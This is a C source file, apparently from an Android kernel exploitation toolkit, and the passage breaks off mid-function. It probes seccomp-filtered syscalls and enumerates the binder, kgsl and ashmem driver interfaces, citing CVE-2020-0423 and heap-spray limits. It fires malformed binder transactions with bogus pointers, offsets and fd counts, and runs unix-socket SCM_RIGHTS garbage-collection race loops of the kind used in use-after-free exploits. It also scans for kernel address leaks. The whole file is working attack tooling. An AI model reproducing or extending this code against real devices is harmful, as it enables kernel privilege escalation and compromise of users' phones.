#include "kit.h"
#include <signal.h>
#include <sys/resource.h>
#include <sys/syscall.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <time.h>

extern volatile int g_stop;
extern int g_busy;
extern int g_pipe;

static void rep(const char *fmt, ...) {
    char buf[600];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    size_t len = (size_t)n < sizeof(buf) ? (size_t)n : sizeof(buf) - 1;
    if (g_pipe < 0) {
        out_printf("%s", buf);
        return;
    }
    size_t off = 0;
    while (off < len) {
        ssize_t w = write(g_pipe, buf + off, len - off);
        if (w <= 0) return;
        off += (size_t)w;
    }
}

struct sys_probe {
    const char *name;
    long nr;
    int kind;
};

#define SP_LIST \
    SP("perf_event_open", __NR_perf_event_open) \
    SP("bpf", __NR_bpf) \
    SP("keyctl", __NR_keyctl) \
    SP("add_key", __NR_add_key) \
    SP("request_key", __NR_request_key) \
    SP("ptrace", __NR_ptrace) \
    SP("process_vm_readv", __NR_process_vm_readv) \
    SP("process_vm_writev", __NR_process_vm_writev) \
    SP("mount", __NR_mount) \
    SP("umount2", __NR_umount2) \
    SP("setuid", __NR_setuid) \
    SP("setresuid", __NR_setresuid) \
    SP("setgid", __NR_setgid) \
    SP("unshare", __NR_unshare) \
    SP("setns", __NR_setns) \
    SP("io_uring_setup", __NR_io_uring_setup) \
    SP("userfaultfd", __NR_userfaultfd) \
    SP("memfd_create", __NR_memfd_create) \
    SP("pidfd_open", __NR_pidfd_open) \
    SP("open_by_handle_at", __NR_open_by_handle_at) \
    SP("name_to_handle_at", __NR_name_to_handle_at) \
    SP("finit_module", __NR_finit_module) \
    SP("init_module", __NR_init_module) \
    SP("delete_module", __NR_delete_module) \
    SP("kexec_load", __NR_kexec_load) \
    SP("syslog", __NR_syslog) \
    SP("swapon", __NR_swapon) \
    SP("acct", __NR_acct) \
    SP("settimeofday", __NR_settimeofday) \
    SP("adjtimex", __NR_adjtimex) \
    SP("sched_setaffinity", __NR_sched_setaffinity) \
    SP("mmap_kernel_hint", __NR_mmap)

static long call_probe(long nr) {
    switch (nr) {
        case __NR_perf_event_open: return syscall(nr, 0L, 0, -1, -1, 0);
        case __NR_bpf: return syscall(nr, 0L, 0L, 0L);
        case __NR_keyctl: return syscall(nr, 0L, 0L, 0L, 0L, 0L);
        case __NR_add_key: return syscall(nr, 0L, 0L, 0L, 0L, 0L);
        case __NR_request_key: return syscall(nr, 0L, 0L, 0L, 0L);
        case __NR_ptrace: return syscall(nr, 0L, 0L, 0L, 0L);
        case __NR_process_vm_readv: return syscall(nr, -1L, 0L, 0L, 0L, 0L);
        case __NR_process_vm_writev: return syscall(nr, -1L, 0L, 0L, 0L, 0L);
        case __NR_mount: return syscall(nr, 0L, 0L, 0L, 0L, 0L);
        case __NR_umount2: return syscall(nr, 0L, 0L);
        case __NR_setuid: return syscall(nr, 0L);
        case __NR_setresuid: return syscall(nr, 0L, 0L, 0L);
        case __NR_setgid: return syscall(nr, 0L);
        case __NR_unshare: return syscall(nr, 0L);
        case __NR_setns: return syscall(nr, -1L, 0L);
        case __NR_io_uring_setup: return syscall(nr, 1L, 0L);
        case __NR_userfaultfd: return syscall(nr, 0L);
        case __NR_memfd_create: return syscall(nr, (long)"kit", 0L);
        case __NR_pidfd_open: return syscall(nr, (long)getpid(), 0L);
        case __NR_open_by_handle_at: return syscall(nr, -1L, 0L, 0L);
        case __NR_name_to_handle_at: return syscall(nr, -1L, 0L, 0L, 0L);
        case __NR_finit_module: return syscall(nr, -1L, 0L, 0L);
        case __NR_init_module: return syscall(nr, 0L, 0L, 0L);
        case __NR_delete_module: return syscall(nr, (long)"x", 0L);
        case __NR_kexec_load: return syscall(nr, 0L, 0L, 0L, 0L);
        case __NR_syslog: return syscall(nr, 3L, 0L, 0L);
        case __NR_swapon: return syscall(nr, 0L, 0L);
        case __NR_acct: return syscall(nr, 0L);
        case __NR_settimeofday: return syscall(nr, 0L, 0L);
        case __NR_adjtimex: return syscall(nr, 0L);
        case __NR_sched_setaffinity: return syscall(nr, 0L, 0L, 0L);
        default: return -999;
    }
}

static const char *verdict(long r, int err) {
    if (r >= 0) return "PASS";
    if (err == EPERM || err == EACCES) return "BLOCKED";
    if (err == ENOSYS) return "NOSYS";
    return "OPEN";
}

struct binder_version_local {
    int32_t protocol_version;
};

struct binder_write_read_local {
    int64_t write_size;
    int64_t write_consumed;
    uint64_t write_buffer;
    int64_t read_size;
    int64_t read_consumed;
    uint64_t read_buffer;
};

#define BINDER_VERSION_CODE 0xC0046209
#define BINDER_WRITE_READ_CODE 0xC0306201

static int binder_cmd(int fd, uint32_t cmd, uint64_t arg, int *err_out) {
    uint32_t wb[4];
    wb[0] = cmd;
    wb[1] = 0;
    wb[2] = (uint32_t)(arg & 0xffffffffULL);
    wb[3] = (uint32_t)(arg >> 32);
    struct binder_write_read_local bwr;
    memset(&bwr, 0, sizeof(bwr));
    int nwords = 2;
    if (cmd == 0x0000630cU || cmd == 0x0000630dU) nwords = 1;
    else if (cmd == 0x0000630eU || cmd == 0x0000630fU) nwords = 4;
    else if (cmd == 0x00006314U) nwords = 3;
    bwr.write_size = (int64_t)(sizeof(uint32_t) * (size_t)nwords);
    bwr.write_buffer = (uint64_t)(uintptr_t)wb;
    int r = ioctl(fd, BINDER_WRITE_READ_CODE, &bwr);
    if (err_out) *err_out = errno;
    return r;
}


static int probe_isolated(long nr, int *sig_out) {
    fflush(stdout);
    pid_t pid = fork();
    if (pid < 0) { *sig_out = 0; return -2; }
    if (pid == 0) {
        errno = 0;
        long r = call_probe(nr);
        int e = errno;
        _exit(r >= 0 ? 0 : (e & 0x7f));
    }
    int status = 0;
    waitpid(pid, &status, 0);
    if (WIFSIGNALED(status)) { *sig_out = WTERMSIG(status); return -1; }
    *sig_out = 0;
    return WEXITSTATUS(status);
}

static void audit_seccomp(void) {
    out_printf("--- 方向 1 · 系统调用过滤面（决定哪些技术路线物理可行）---\n");
    static struct sys_probe list[] = {
#define SP(n, nr) { n, nr, 0 },
        SP_LIST
#undef SP
    };
    int n = (int)(sizeof(list) / sizeof(list[0]));
    int blocked = 0, open_ = 0, nosys = 0, pass = 0, killed = 0;
    for (int i = 0; i < n; i++) {
        int sig = 0;
        int e = probe_isolated(list[i].nr, &sig);
        if (sig) {
            killed++;
            out_printf("  %-18s nr=%-4ld KILLED  signal=%d%s\n", list[i].name, list[i].nr, sig, sig == 31 ? " (seccomp 直接杀进程)" : "");
            continue;
        }
        if (e == -2) { out_printf("  %-18s nr=%-4ld FORKFAIL\n", list[i].name, list[i].nr); continue; }
        const char *v = (e == 0) ? "PASS" : verdict(-1, e);
        if (!strcmp(v, "BLOCKED")) blocked++;
        else if (!strcmp(v, "OPEN")) open_++;
        else if (!strcmp(v, "NOSYS")) nosys++;
        else pass++;
        out_printf("  %-18s nr=%-4ld %-7s errno=%d %s\n", list[i].name, list[i].nr, v, e, e ? strerror(e) : "none");
    }
    out_printf("  小结：放行 %d / 被拦 %d / 未实现 %d / 成功 %d / 被 seccomp 杀 %d\n", open_, blocked, nosys, pass, killed);
}

static void audit_binder(void) {
    out_printf("--- 方向 2 · binder 命令面（CVE-2020-0423 所在一族）---\n");
    int fd = open("/dev/binder", O_RDWR | O_CLOEXEC);
    if (fd < 0) {
        out_printf("  open /dev/binder 失败: %s\n", strerror(errno));
        return;
    }
    struct binder_version_local v;
    memset(&v, 0, sizeof(v));
    if (ioctl(fd, BINDER_VERSION_CODE, &v) == 0) out_printf("  BINDER_VERSION protocol=%d\n", (int)v.protocol_version);
    static const struct { const char *n; uint32_t c; } cmds[] = {
        { "BC_ENTER_LOOPER", 0x0000630cU },
        { "BC_INCREFS h0", 0x00007204U },
        { "BC_ACQUIRE h0", 0x00007205U },
        { "BC_RELEASE h0", 0x00007206U },
        { "BC_DECREFS h0", 0x00007207U },
        { "BC_INCREFS_DONE", 0x00007208U },
        { "BC_ACQUIRE_DONE", 0x00007209U },
        { "BC_FREE_BUFFER", 0x0000720bU },
        { "BC_DEAD_BINDER_DONE", 0x00007216U },
        { "BC_EXIT_LOOPER", 0x0000630dU }
    };
    for (int i = 0; i < (int)(sizeof(cmds) / sizeof(cmds[0])); i++) {
        int e = 0;
        int r = binder_cmd(fd, cmds[i].c, 0, &e);
        out_printf("  %-20s ret=%-3d errno=%s\n", cmds[i].n, r, r < 0 ? strerror(e) : "none");
    }
    close(fd);
}

static void audit_kgsl(void) {
    out_printf("--- 方向 3 · kgsl 图形驱动（sysfs 全拒，但节点本身可开）---\n");
    int fd = open("/dev/kgsl-3d0", O_RDWR | O_NONBLOCK);
    if (fd < 0) {
        out_printf("  open 失败: %s\n", strerror(errno));
        return;
    }
    uint32_t ver[4];
    memset(ver, 0, sizeof(ver));
    unsigned long verl_cmds[4] = { 0x80100900UL, 0xC0100900UL, 0x80040900UL, 0x80080904UL };
    for (int vi = 0; vi < 4; vi++) {
        memset(ver, 0, sizeof(ver));
        if (ioctl(fd, verl_cmds[vi], ver) == 0) {
            out_printf("  GET_VERSION[0x%08lx] drv=%u.%u dev=%u.%u\n", verl_cmds[vi], ver[0], ver[1], ver[2], ver[3]);
        } else {
            out_printf("  GET_VERSION[0x%08lx] 失败: %s\n", verl_cmds[vi], strerror(errno));
        }
    }
    unsigned int flags = 0;
    unsigned long flag_cmds[3] = { 0x80040901UL, 0x8004091fUL, 0xC004091fUL };
    for (int fi = 0; fi < 3; fi++) {
        flags = 0;
        if (ioctl(fd, flag_cmds[fi], &flags) == 0) out_printf("  GET_FLAGS[0x%08lx] 0x%08x\n", flag_cmds[fi], flags);
        else out_printf("  GET_FLAGS[0x%08lx] 失败: %s\n", flag_cmds[fi], strerror(errno));
    }
    static const unsigned int types[] = { 1, 6, 7, 8, 9, 12, 13, 14, 15, 16, 17, 18 };
    for (int i = 0; i < (int)(sizeof(types) / sizeof(types[0])); i++) {
        struct {
            uint32_t type;
            uint32_t pad;
            void *value;
            size_t size;
        } gp;
        unsigned char buf[128];
        memset(&gp, 0, sizeof(gp));
        memset(buf, 0, sizeof(buf));
        gp.type = types[i];
        gp.value = buf;
        gp.size = sizeof(buf);
        if (ioctl(fd, 0xC0180902UL, &gp) == 0) {
            out_printf("  prop type=%-2u ok size=%-3zu head=%02x%02x%02x%02x\n", types[i], gp.size, buf[0], buf[1], buf[2], buf[3]);
        } else {
            out_printf("  prop type=%-2u 失败: %s\n", types[i], strerror(errno));
        }
    }
    close(fd);
}

static void audit_ashmem(void) {
    out_printf("--- 方向 4 · ashmem 共享内存节点 ---\n");
    int fd = open("/dev/ashmem", O_RDWR);
    if (fd < 0) {
        out_printf("  open 失败: %s\n", strerror(errno));
        return;
    }
    char nm[256];
    memset(nm, 0, sizeof(nm));
    strcpy(nm, "kit");
    unsigned long name_cmds[2] = { 0x40507701UL, 0x41007701UL };
    int name_ok = 0;
    for (int i = 0; i < 2; i++) {
        if (ioctl(fd, name_cmds[i], nm) == 0) { out_printf("  SET_NAME[0x%08lx] ok\n", name_cmds[i]); name_ok = 1; break; }
        out_printf("  SET_NAME[0x%08lx] 失败: %s\n", name_cmds[i], strerror(errno));
    }
    if (name_ok) {
        memset(nm, 0, sizeof(nm));
        if (ioctl(fd, 0x80807702UL, nm) == 0) out_printf("  GET_NAME ok len=%zu\n", strlen(nm));
        else out_printf("  GET_NAME[0x80807702] 失败: %s\n", strerror(errno));
    }
    if (ioctl(fd, _IOW(0x77, 3, size_t), (size_t)4096) == 0) out_printf("  SET_SIZE 4096 ok\n");
    else out_printf("  SET_SIZE 失败: %s\n", strerror(errno));
    if (ioctl(fd, _IOW(0x77, 3, size_t), (size_t)0x7ffffff0UL) == 0) out_printf("  SET_SIZE 0x7ffffff0 ok\n");
    else out_printf("  SET_SIZE 2G 失败: %s\n", strerror(errno));
    unsigned long pin_cmds[2] = { 0x40087705UL, 0x40087704UL };
    for (int i = 0; i < 2; i++) {
        if (ioctl(fd, pin_cmds[i], (size_t)0) == 0) { out_printf("  PIN[0x%08lx] ok\n", pin_cmds[i]); break; }
        out_printf("  PIN[0x%08lx] 失败: %s\n", pin_cmds[i], strerror(errno));
    }
    unsigned long unpin_cmds[2] = { 0x40087706UL, 0x40087705UL };
    for (int i = 0; i < 2; i++) {
        if (ioctl(fd, unpin_cmds[i], (size_t)0) == 0) { out_printf("  UNPIN[0x%08lx] ok\n", unpin_cmds[i]); break; }
        out_printf("  UNPIN[0x%08lx] 失败: %s\n", unpin_cmds[i], strerror(errno));
    }
    unsigned long purge_cmds[2] = { 0x40087708UL, 0x40087709UL };
    for (int i = 0; i < 2; i++) {
        if (ioctl(fd, purge_cmds[i], (size_t)0) == 0) { out_printf("  PURGE[0x%08lx] ok\n", purge_cmds[i]); break; }
        out_printf("  PURGE[0x%08lx] 失败: %s\n", purge_cmds[i], strerror(errno));
    }
    close(fd);
}

static void audit_aslr(void) {
    out_printf("--- 方向 5 · ASLR / 地址随机化可判性 ---\n");
    void *a = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    void *b = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    void *c = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    out_printf("  mmap 三连: %p %p %p\n", a, b, c);
    if (a != MAP_FAILED && b != MAP_FAILED) {
        out_printf("  相邻差=%ld 低 16 位=0x%04lx 说明用户态 ASLR %s\n",
                  (long)((char *)b - (char *)a), (unsigned long)((uintptr_t)a & 0xffff),
                  (((uintptr_t)a & 0xffff) == 0) ? "页对齐但高熵" : "高熵");
    }
    int fd = open("/proc/self/maps", O_RDONLY);
    if (fd >= 0) {
        char buf[256];
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n > 0) {
            buf[n] = 0;
            char *nl = strchr(buf, '\n');
            if (nl) *nl = 0;
            out_printf("  maps 首行: %s\n", buf);
        }
    }
    out_printf("  注：内核段地址不可读（kptr_restrict/kallsyms 全拒），内核 KASLR 只能靠后续泄漏面判定。\n");
}

static void audit_limits(void) {
    out_printf("--- 方向 6 · 资源与配额（决定堆喷规模上限）---\n");
    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl) == 0) out_printf("  NOFILE cur=%ld max=%ld\n", (long)rl.rlim_cur, (long)rl.rlim_max);
    if (getrlimit(RLIMIT_AS, &rl) == 0) out_printf("  AS     cur=%ld max=%ld\n", (long)rl.rlim_cur, (long)rl.rlim_max);
    if (getrlimit(RLIMIT_MEMLOCK, &rl) == 0) out_printf("  MEMLOCK cur=%ld max=%ld\n", (long)rl.rlim_cur, (long)rl.rlim_max);
    long pages = sysconf(_SC_PHYS_PAGES);
    long psz = sysconf(_SC_PAGESIZE);
    if (pages > 0 && psz > 0) out_printf("  物理内存 %ld MB\n", (pages * psz) / (1024 * 1024));
}

static void task_kgsl_scan(int sec);
static void task_kgsl_sizes(int sec);
static void task_kgsl_call(void);
static void task_leak_surface(int sec);
static void task_dev_probe(int sec);
static void task_sys_write(int sec);
struct kbwr {
    uint64_t write_size;
    uint64_t write_consumed;
    uint64_t write_buffer;
    uint64_t read_size;
    uint64_t read_consumed;
    uint64_t read_buffer;
};

static long bt_write(int fd, unsigned int code, unsigned int flags, void *dptr, uint64_t dsize, void *optr, uint64_t osize, int *err) {
    unsigned char wb[4 + 64];
    struct kbwr b;
    memset(wb, 0, sizeof(wb));
    *(unsigned int *)wb = 0x40406300U;
    unsigned char *t = wb + 4;
    *(unsigned int *)(t + 0) = 0;
    *(unsigned long *)(t + 8) = 0;
    *(unsigned int *)(t + 16) = code;
    *(unsigned int *)(t + 20) = flags;
    memcpy(t + 32, &dsize, 8);
    memcpy(t + 40, &osize, 8);
    uint64_t dp = (uint64_t)(uintptr_t)dptr;
    uint64_t op = (uint64_t)(uintptr_t)optr;
    memcpy(t + 48, &dp, 8);
    memcpy(t + 56, &op, 8);
    memset(&b, 0, sizeof(b));
    b.write_size = sizeof(wb);
    b.write_buffer = (uint64_t)(uintptr_t)wb;
    b.read_size = 0;
    b.read_buffer = 0;
    int e = 0;
    errno = 0;
    long r = ioctl(fd, 0xc0306201UL, &b);
    e = errno;
    if (err) *err = e;
    errno = e;
    return r < 0 ? -1 : 0;
}

static volatile int bt_timeout = 0;
static void bt_on_alarm(int s) { (void)s; bt_timeout = 1; }

static long bt_recv(int fd, unsigned char *dst, unsigned long long cap, unsigned long long *got, int ms) {
    struct kbwr b;
    memset(&b, 0, sizeof(b));
    b.read_size = cap;
    b.read_buffer = (uint64_t)(uintptr_t)dst;
    bt_timeout = 0;
    signal(SIGALRM, bt_on_alarm);
    alarm(ms > 0 ? (unsigned)((ms + 999) / 1000) : 0);
    errno = 0;
    long r = ioctl(fd, 0xc0306201UL, &b);
    int e = errno;
    alarm(0);
    if (got) *got = (unsigned long long)b.read_consumed;
    errno = e;
    if (r < 0) return -(long)e;
    return (long)b.read_consumed;
}

static int bt_prep(int fd) {
    void *m = mmap(NULL, 1 << 17, PROT_READ, MAP_PRIVATE, fd, 0);
    unsigned int looper = 0x0000630cU;
    struct kbwr b;
    memset(&b, 0, sizeof(b));
    b.write_size = 4;
    b.write_buffer = (uint64_t)(uintptr_t)&looper;
    b.read_size = 0;
    b.read_buffer = 0;
    errno = 0;
    int r = ioctl(fd, 0xc0306201UL, &b) < 0 ? -1 : 0;
    rep("  looper=%s mmap=%s\n", r ? "失败" : "成功", m == MAP_FAILED ? "失败" : "成功");
    return r;
}

static void bt_words(const char *tag, long r, int e, unsigned char *rb, unsigned long long n) {
    char seq[260];
    size_t off = 0;
    seq[0] = 0;
    unsigned long long cnt = n / 4;
    if (cnt > 10) cnt = 10;
    for (unsigned long long i = 0; i < cnt; i++) {
        int k = snprintf(seq + off, sizeof(seq) - off, "%s0x%08x", i ? " " : "", *(unsigned int *)(rb + i * 4));
        if (k <= 0) break;
        off += (size_t)k;
        if (off >= sizeof(seq) - 20) break;
    }
    rep("    %-28s ret=%ld errno=%d read=%llu [%s]\n", tag, r, e, n, seq);
}

static int bt_handle_in(unsigned char *rb, unsigned long long n) {
    for (unsigned long long i = 0; i + 8 <= n; i += 4) {
        if ((*(unsigned int *)(rb + i) & 0xffffU) == 0x7203U) {
            unsigned int v = *(unsigned int *)(rb + i + 4);
            if (v < 0x10000U) return (int)v;
        }
    }
    return -1;
}

static long bt_call(int fd, const char *tag, unsigned int code, unsigned int flags, void *d, uint64_t dsize, void *o, uint64_t osize, int wait_ms) {
    unsigned char rb[8192];
    unsigned long long got = 0;
    int e = 0;
    memset(rb, 0, sizeof(rb));
    if (bt_write(fd, code, flags, d, dsize, o, osize, &e) < 0) {
        rep("    %-28s 写失败 errno=%d\n", tag, e);
        return -1;
    }
    long rd = bt_recv(fd, rb, sizeof(rb), &got, wait_ms);
    bt_words(tag, rd, errno, rb, got);
    return rd;
}

static int bt_get_service(int fd, const char *name, const char *tag) {
    unsigned char d[64];
    unsigned char rb[8192];
    unsigned long long got = 0;
    memset(rb, 0, sizeof(rb));
    memset(d, 0, sizeof(d));
    int len = (int)strlen(name);
    if (len > 24) len = 24;
    *(int *)d = len;
    for (int i = 0; i < len; i++) d[4 + i * 2] = (unsigned char)name[i];
    uint64_t dsize = (uint64_t)(4 + (len + 1) * 2);
    if (bt_write(fd, 1, 0, d, dsize, NULL, 0, NULL) < 0) {
        rep("    %-28s 写失败 errno=%d\n", tag, errno);
        return -1;
    }
    long rd = bt_recv(fd, rb, sizeof(rb), &got, 2500);
    bt_words(tag, rd, errno, rb, got);
    int h = bt_handle_in(rb, got);
    if (h >= 0) rep("        → 拿到服务句柄 handle=%d\n", h);
    return h;
}

static void task_binder_tx(void) {
    int fd = open("/dev/binder", O_RDWR);
    if (fd < 0) {
        rep("  /dev/binder 打开失败 errno=%d\n", errno);
        return;
    }
    int proto = 8;
    ioctl(fd, 0xc0046209UL, &proto);
    bt_prep(fd);
    unsigned char d[256];
    unsigned char o[16];
    memset(d, 0, sizeof(d));
    memset(o, 0, sizeof(o));

    bt_call(fd, "基线 空事务 code=0", 0, 0, d, 0, o, 0, 2500);

    memset(o, 0, 8);
    *(unsigned int *)o = 0;
    *(unsigned int *)(o + 4) = 24;

    rep("  · 控制组 · 合法取服务（证明事务管道是否真通到 servicemanager）\n");
    bt_get_service(fd, "media.player", "GET_SERVICE media.player");
    bt_get_service(fd, "media.camera", "GET_SERVICE media.camera");
    bt_get_service(fd, "SurfaceFlinger", "GET_SERVICE SurfaceFlinger");
    bt_get_service(fd, "activity", "GET_SERVICE activity");

    rep("  · 敌对组 · 六种畸形载荷（每发都要看 reply 词序是否分化）\n");

    memset(d, 0, 24);
    bt_call(fd, "大code 平对象", 0x7fffffffU, 0x7f, d, 24, o, 8, 600);

    memset(d, 0, 24);
    *(unsigned int *)d = 6;
    *(unsigned int *)(d + 4) = 0x7f;
    *(unsigned long *)(d + 8) = 0x7fffffffUL;
    bt_call(fd, "FDA 伪 fd 数 0x7fffffff", 1, 0x7f, d, 24, o, 8, 600);

    memset(d, 0, 24);
    *(unsigned int *)d = 7;
    *(unsigned int *)(d + 4) = 0x7f;
    *(unsigned long *)(d + 8) = 0xdeadbeef000UL;
    bt_call(fd, "POINTER 内核区指针", 1, 0x7f, d, 24, o, 8, 600);

    memset(o, 0, 8);
    *(unsigned int *)o = 0xffffffffU;
    *(unsigned int *)(o + 4) = 0xffffffffU;
    bt_call(fd, "offset 0xffffffff", 1, 0x7f, d, 24, o, 8, 600);

    bt_call(fd, "零长载荷带偏移", 1, 0x7f, d, 0, o, 8, 600);
    bt_call(fd, "1MB 载荷空指针", 1, 0x7f, NULL, 1048576ULL, NULL, 0, 600);

    rep("  · 控制组 · 合法对象引用（真 fd 数组，看翻译成功与失败是否可分辨）\n");
    memset(d, 0, 24);
    *(unsigned int *)d = 5;
    *(unsigned int *)(d + 4) = 0x7f;
    *(unsigned long *)(d + 8) = 0;
    bt_call(fd, "FD 类型 fd=0 真句柄", 1, 0x7f, d, 24, o, 8, 600);

    struct timespec t0;
    struct timespec t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    unsigned long long sent = 0;
    unsigned long long bad = 0;
    int last = -1;
    int chg = 0;
    memset(d, 0, 24);
    *(unsigned int *)d = 6;
    *(unsigned int *)(d + 4) = 0x7f;
    *(unsigned long *)(d + 8) = 0x7fffffffUL;
    unsigned char srb[8192];
    unsigned long long tick = 0;
    while (!g_stop) {
        int e = 0;
        if (bt_write(fd, 1, 0x7f, d, 24, o, 8, &e) < 0) {
            bad++;
            if (last != e) {
                chg++;
                last = e;
            }
        }
        sent++;
        if (++tick >= 64) {
            tick = 0;
            bt_recv(fd, srb, sizeof(srb), NULL, 0);
        }
        clock_gettime(CLOCK_MONOTONIC, &t1);
        if (t1.tv_sec - t0.tv_sec >= 3) break;
    }
    rep("    事务风暴 3 秒 sent=%llu bad=%llu errno变点=%d last=%d\n", sent, bad, chg, last);
    close(fd);
}

static int audit_body(int argc, char **argv);
int cmd_audit(int argc, char **argv) {
    return out_run_isolated(audit_body, argc, argv, "诊断");
}

static int audit_body(int argc, char **argv) {
    out_printf("=== 全向诊断 · 十面一次跑完 ===\n");
    char env[256];
    env_line(env, sizeof(env));
    out_printf("%s\n", env);
    audit_seccomp();
    audit_binder();
    audit_kgsl();
    audit_ashmem();
    audit_aslr();
    audit_limits();
    out_printf("--- 方向 7/10 · kgsl 全部 ioctl 编号盲扫（192 组，跑 12 秒，只报非 ENOTTY 的）---\n");
    task_kgsl_scan(12);
    out_printf("--- 方向 7b/10 · kgsl 每条命令按 4..256 字节扫尺寸，找真结构体大小 ---\n");
    task_kgsl_sizes(0);
    out_printf("--- 方向 7c/10 · kgsl 真结构体调用（建上下文/切上下文/等时间戳/提交命令缓冲）---\n");
    task_kgsl_call();
    out_printf("--- 方向 8/10 · 内核地址泄漏面逐条读 ---\n");
    task_leak_surface(1);
    out_printf("--- 方向 9/10 · 设备节点读写面全扫 ---\n");
    task_dev_probe(1);
    task_sys_write(1);
    out_printf("--- 方向 11/11 · binder 事务面真发（BC_TRANSACTION 敌对载荷）---\n");
    task_binder_tx();
    out_printf("--- 方向 10 · 已确认的 /proc · /sys 拒绝面 ---\n");
    out_printf("  kallsyms/config.gz/modules/slabinfo/kmsg/version/cmdline 全部 Permission denied（v0.3 起反复确认，不再重测）\n");
    out_printf("可用面清单：unix socket 全功能 · binder 读写 · kgsl 节点可开 · ashmem 节点可开 · /proc/net/unix 可读\n");
    out_printf("=== 全向诊断结束 ===\n");
    return 0;
}

static int send_fd(int sock, int fd, int len) {
    static char data[4096];
    char cbuf[CMSG_SPACE(sizeof(int))];
    if (len < 16) len = 16;
    if (len > (int)sizeof(data)) len = (int)sizeof(data);
    memset(data, 'F', (size_t)len);
    memset(cbuf, 0, sizeof(cbuf));
    struct iovec iov;
    iov.iov_base = data;
    iov.iov_len = (size_t)len;
    struct msghdr m;
    memset(&m, 0, sizeof(m));
    m.msg_iov = &iov;
    m.msg_iovlen = 1;
    m.msg_control = cbuf;
    m.msg_controllen = sizeof(cbuf);
    struct cmsghdr *c = CMSG_FIRSTHDR(&m);
    c->cmsg_level = SOL_SOCKET;
    c->cmsg_type = SCM_RIGHTS;
    c->cmsg_len = CMSG_LEN(sizeof(int));
    memcpy(CMSG_DATA(c), &fd, sizeof(fd));
    return (int)sendmsg(sock, &m, MSG_DONTWAIT | MSG_NOSIGNAL);
}

static int take_fd(int sock, int flags) {
    static char data[1024];
    char cbuf[CMSG_SPACE(sizeof(int) * 4)];
    struct iovec iov;
    iov.iov_base = data;
    iov.iov_len = sizeof(data);
    struct msghdr m;
    memset(&m, 0, sizeof(m));
    m.msg_iov = &iov;
    m.msg_iovlen = 1;
    m.msg_control = cbuf;
    m.msg_controllen = sizeof(cbuf);
    int r = (int)recvmsg(sock, &m, flags | MSG_DONTWAIT | MSG_CMSG_CLOEXEC);
    if (r < 0) return -1;
    for (struct cmsghdr *c = CMSG_FIRSTHDR(&m); c != NULL; c = CMSG_NXTHDR(&m, c)) {
        if (c->cmsg_level == SOL_SOCKET && c->cmsg_type == SCM_RIGHTS) {
            int fd;
            memcpy(&fd, CMSG_DATA(c), sizeof(int));
            return fd;
        }
    }
    return -1;
}

struct tstat {
    volatile long a;
    volatile long b;
    volatile long c;
};

static void *t_gc_pair(void *arg) {
    struct tstat *s = (struct tstat *)arg;
    while (!g_stop) {
        int sv[2];
        if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0) {
            usleep(1000);
            continue;
        }
        fcntl(sv[0], F_SETFL, fcntl(sv[0], F_GETFL) | O_NONBLOCK);
        fcntl(sv[1], F_SETFL, fcntl(sv[1], F_GETFL) | O_NONBLOCK);
        send_fd(sv[0], sv[1], 256);
        close(sv[1]);
        close(sv[0]);
        s->a++;
    }
    return NULL;
}

static void *t_send_hold(void *arg) {
    struct tstat *s = (struct tstat *)arg;
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0) return NULL;
    fcntl(sv[0], F_SETFL, fcntl(sv[0], F_GETFL) | O_NONBLOCK);
    fcntl(sv[1], F_SETFL, fcntl(sv[1], F_GETFL) | O_NONBLOCK);
    while (!g_stop) {
        if (send_fd(sv[0], sv[1], 256) >= 0) s->b++;
        int d = take_fd(sv[1], 0);
        if (d >= 0) close(d);
    }
    close(sv[0]);
    close(sv[1]);
    return NULL;
}

static void task_unix_storm(int sec) {
    struct tstat s;
    memset(&s, 0, sizeof(s));
    g_stop = 0;
    pthread_t a, b, c;
    pthread_create(&a, NULL, t_gc_pair, &s);
    pthread_create(&b, NULL, t_gc_pair, &s);
    pthread_create(&c, NULL, t_send_hold, &s);
    for (int i = 0; i < sec; i++) {
        sleep(1);
        rep("    t=%ds gc_pairs=%ld send=%ld\n", i + 1, s.a, s.b);
    }
    g_stop = 1;
    pthread_join(a, NULL);
    pthread_join(b, NULL);
    pthread_join(c, NULL);
    rep("    end gc_pairs=%ld send=%ld\n", s.a, s.b);
}

static void task_peek_alive(int sec) {
    g_stop = 0;
    long cyc = 0, ok = 0, bad = 0;
    time_t t0 = time(NULL);
    int hold[64];
    int n = 0;
    while ((long)(time(NULL) - t0) < sec) {
        int sv[2];
        if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0) break;
        fcntl(sv[0], F_SETFL, fcntl(sv[0], F_GETFL) | O_NONBLOCK);
        fcntl(sv[1], F_SETFL, fcntl(sv[1], F_GETFL) | O_NONBLOCK);
        cyc++;
        send_fd(sv[0], sv[1], 256);
        send_fd(sv[1], sv[0], 256);
        int d = take_fd(sv[1], MSG_PEEK);
        if (d >= 0) hold[n++] = d;
        close(sv[0]);
        close(sv[1]);
        if (n >= 64) {
            for (int i = 0; i < n; i++) {
                struct sockaddr_un sa;
                socklen_t sl = sizeof(sa);
                if (getsockname(hold[i], (struct sockaddr *)&sa, &sl) == 0) ok++;
                else bad++;
                close(hold[i]);
            }
            n = 0;
        }
    }
    rep("    cyc=%ld touch_ok=%ld touch_bad=%ld\n", cyc, ok, bad);
}

static void task_peek_stale(int sec) {
    long cyc = 0, bad = 0, ok = 0;
    time_t t0 = time(NULL);
    while ((long)(time(NULL) - t0) < sec) {
        int sv[2];
        if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0) break;
        fcntl(sv[0], F_SETFL, fcntl(sv[0], F_GETFL) | O_NONBLOCK);
        fcntl(sv[1], F_SETFL, fcntl(sv[1], F_GETFL) | O_NONBLOCK);
        cyc++;
        send_fd(sv[0], sv[1], 256);
        send_fd(sv[1], sv[0], 256);
